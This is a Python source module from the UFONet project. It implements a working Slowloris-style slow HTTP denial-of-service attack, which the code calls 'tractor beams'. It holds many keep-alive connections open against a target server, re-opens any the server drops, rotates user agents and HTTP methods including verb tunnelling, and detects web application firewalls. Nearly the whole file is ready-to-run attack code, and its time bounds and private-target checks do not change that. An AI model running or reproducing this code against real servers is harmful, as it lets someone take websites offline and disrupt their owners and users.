#!/usr/bin/env python3 
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._http_attack import (
    AttackError,
    MAX_DURATION,
    close_socket,
    load_user_agents,
    make_tls_context,
    parse_target,
    resolve_addresses,
    resolve_target,
)
from core._target import target_host_port
import random
import re
import socket
import time
from pathlib import Path

# UFONet Slow HTTP requests (LORIS) + [AI] WAF Detection
#
# The historical count-based weapon.  It keeps its original
# "requests = number of tractor beams" semantics, but the implementation was
# rewritten because the old one:
#   * looped forever with 'while True' and re-opened dead sockets without
#     any bound, so it could never be stopped cleanly,
#   * appended the socket to the list *outside* the try/except, so a failed
#     connection raised NameError (or kept a stale socket),
#   * never closed the sockets it opened,
#   * ignored TLS verification entirely,
#   * referenced 'signature'/'t' before assignment while scanning the WAF
#     list, which raised a NameError on the first malformed entry.
#
# The new version bounds the re-link loop, closes every socket it owns,
# verifies TLS by default and refuses private/special targets unless the
# operator explicitly opts in.

WAF_SIGNATURE_SEPARATOR = "##"
DEFAULT_MAX_SECONDS = 300.0


def _waf_list():
    """Read the WAF signature list independently of the current directory."""
    fallback = []
    wafs_file = Path(__file__).resolve().parents[2] / "core" / "txt" / "wafs.txt"
    try:
        with wafs_file.open("r", encoding="utf-8", errors="replace") as handle:
            fallback = handle.readlines()
    except OSError:
        fallback = []
    return fallback


def _detect_waf(self, line):
    """Report a WAF signature match on one response line."""
    try:
        text = line.decode("utf-8", "replace")
    except Exception:
        return
    for entry in _waf_list():
        if WAF_SIGNATURE_SEPARATOR not in entry:
            continue
        signature, vendor = entry.split(WAF_SIGNATURE_SEPARATOR, 1)
        if signature and signature in text:
            print("[Info] [AI] [Control] FIREWALL DETECTED!! -> [" ,
                  str(vendor.split("\n")[0]) , "]")
            self.warn_flag = True
            return


def _resolve_endpoint(self, target):
    """Resolve a target once and return (hostname, port, family, address)."""
    host, port = target_host_port(target)
    addresses = resolve_addresses(
        host,
        port,
        allow_private=getattr(self, 'allow_private', False),
    )
    family, address = addresses[0]
    return host, port, family, address


def setupSocket(self, ip):
    """Open one slow HTTP connection and return (socket, host)."""
    method = random.choice(self.methods)
    host, port, family, address = _resolve_endpoint(self, ip)
    server_name = getattr(self, 'server_name', None) or host
    self.user_agent = random.choice(self.agents).strip()
    sock = None
    try:
        sock = socket.socket(family, socket.SOCK_STREAM)
        sock.settimeout(10)
        sock.connect((address, port))
        if port == 443:
            ctx = make_tls_context(getattr(self, 'strict_tls', True))
            sock = ctx.wrap_socket(sock, server_hostname=server_name)
        if method == "GET":
            http_req = "GET / HTTP/1.1\r\nHost: "+str(host)+"\r\nUser-Agent: "+str(self.user_agent)+"\r\nConnection: keep-alive\r\nCache-Control: no-cache\r\n\r\n"
        elif method == "POST":
            http_req = "POST / HTTP/1.1\r\nHost: "+str(host)+"\r\nUser-Agent: "+str(self.user_agent)+"\r\nConnection: keep-alive\r\nCache-Control: no-cache\r\n\r\n"
        else:
            http_req = "POST / HTTP/1.1\r\nHost: "+str(host)+"\r\nX-HTTP-Method: PUT\r\nUser-Agent: "+str(self.user_agent)+"\r\nConnection: keep-alive\r\nCache-Control: no-cache\r\n\r\n" # "Verb Tunneling Abuse" -> [RFC2616]
        sock.sendall(http_req.encode('utf-8'))
        resp = sock.recv(1280).split("\n".encode('utf-8'))
        for l in resp:
            if "Location:".encode('utf-8') in l:
                try:
                    redirect = re.findall(
                        r'https?://(?:[-\w.]|(?:%[\da-fA-F]{2}))+', l)[0]
                    redirect_host, redirect_port = target_host_port(redirect)
                    redirect_addresses = resolve_addresses(
                        redirect_host,
                        redirect_port,
                        allow_private=getattr(self, 'allow_private', False),
                    )
                    ip = redirect_addresses[0][1]
                except Exception:
                    pass
            else:
                _detect_waf(self, l)
        if getattr(self, 'warn_flag', False):
            # A firewall was detected: drop the connection and let the
            # caller decide what to do.
            close_socket(sock)
            return None, ip
        return sock, ip
    except Exception:
        # Never leak a socket when the handshake or the request fails.
        close_socket(sock)
        raise


def tractor(self, ip, requests, max_seconds=DEFAULT_MAX_SECONDS):
    """Open `requests` slow connections and keep them alive for a bounded time."""
    n = 0
    total = max(1, int(requests))
    deadline = time.time() + max(1.0, float(max_seconds))
    sockets = []
    connected = 0
    try:
        for i in range(total):
            n += 1
            sock = None
            try:
                sock, ip = setupSocket(self, ip)
                if sock is None:
                    continue
                connected += 1
                sockets.append(sock)
                print("[Info] [AI] [LORIS] Firing 'tractor beam' ["+str(n)+"] -> [CONNECTED!]")
            except Exception:
                print("[Error] [AI] [LORIS] Failed to engage with 'tractor beam' ["+str(n)+"]")
                continue
        if not connected:
            # The target refused every single connection: there is nothing to
            # keep alive, so abort instead of spinning forever.
            print("[Error] [AI] [LORIS] Failing to engage... -> Is still target online? -> [Checking!]")
            return
        # Re-link the sockets that the target closed, but only while the
        # bounded window is still open.  The old implementation looped
        # forever here.
        while time.time() < deadline and not getattr(self, 'stop_flag', False):
            for sock in list(sockets):
                try:
                    sock.settimeout(0.2)
                    if sock.recv(1) == b'':
                        sockets.remove(sock)
                        close_socket(sock)
                except socket.timeout:
                    continue
                except Exception:
                    if sock in sockets:
                        sockets.remove(sock)
                    close_socket(sock)
            for i in range(total - len(sockets)):
                if time.time() >= deadline:
                    break
                if getattr(self, 'stop_flag', False):
                    break
                try:
                    sock, ip = setupSocket(self, ip)
                    if sock is not None:
                        sockets.append(sock)
                        print("[Info] [AI] [LORIS] Re-opening closed 'tractor beam' -> [RE-LINKED!]")
                except Exception:
                    pass
            time.sleep(0.5)
    except Exception:
        if self.warn_flag == False:
            print("[Error] [AI] [LORIS] Failing to engage... -> Is still target online? -> [Checking!]")
        else:
            print("[Info] [AI] [LORIS] The attack may not be effective due to the presence of a [FIREWALL] that blocks persistent connections -> [ABORTING!]")
    finally:
        for sock in sockets:
            close_socket(sock)
        sockets = []


class LORIS(object):
    def __init__(self, strict_tls=True, allow_private=False, max_seconds=DEFAULT_MAX_SECONDS):
        self.warn_flag = False
        self.stop_flag = False
        self.sockets = []
        self.agents = load_user_agents()
        self.methods = ['GET', 'POST', 'X-METHOD'] # supported HTTP requests methods
        self.strict_tls = bool(strict_tls)
        self.allow_private = bool(allow_private)
        self.max_seconds = max(1.0, min(float(max_seconds), float(MAX_DURATION)))
        self.server_name = None

    def attacking(self, target, requests):
        print("[Info] [AI] Slow HTTP requests (LORIS) is ready to fire: [" , requests, "tractor beams ]")
        try:
            parsed = parse_target(target)
            resolved = resolve_target(
                parsed,
                allow_private=getattr(self, 'allow_private', False),
            )
        except AttackError as exc:
            print("[Error] [AI] [LORIS] Invalid target -> [" + str(exc) + "]")
            return
        self.server_name = resolved.target.host
        address = resolved.addresses[0][3]
        endpoint = "%s:%d" % (address, resolved.target.port)
        tractor(self, endpoint, requests, self.max_seconds) # attack with LORIS
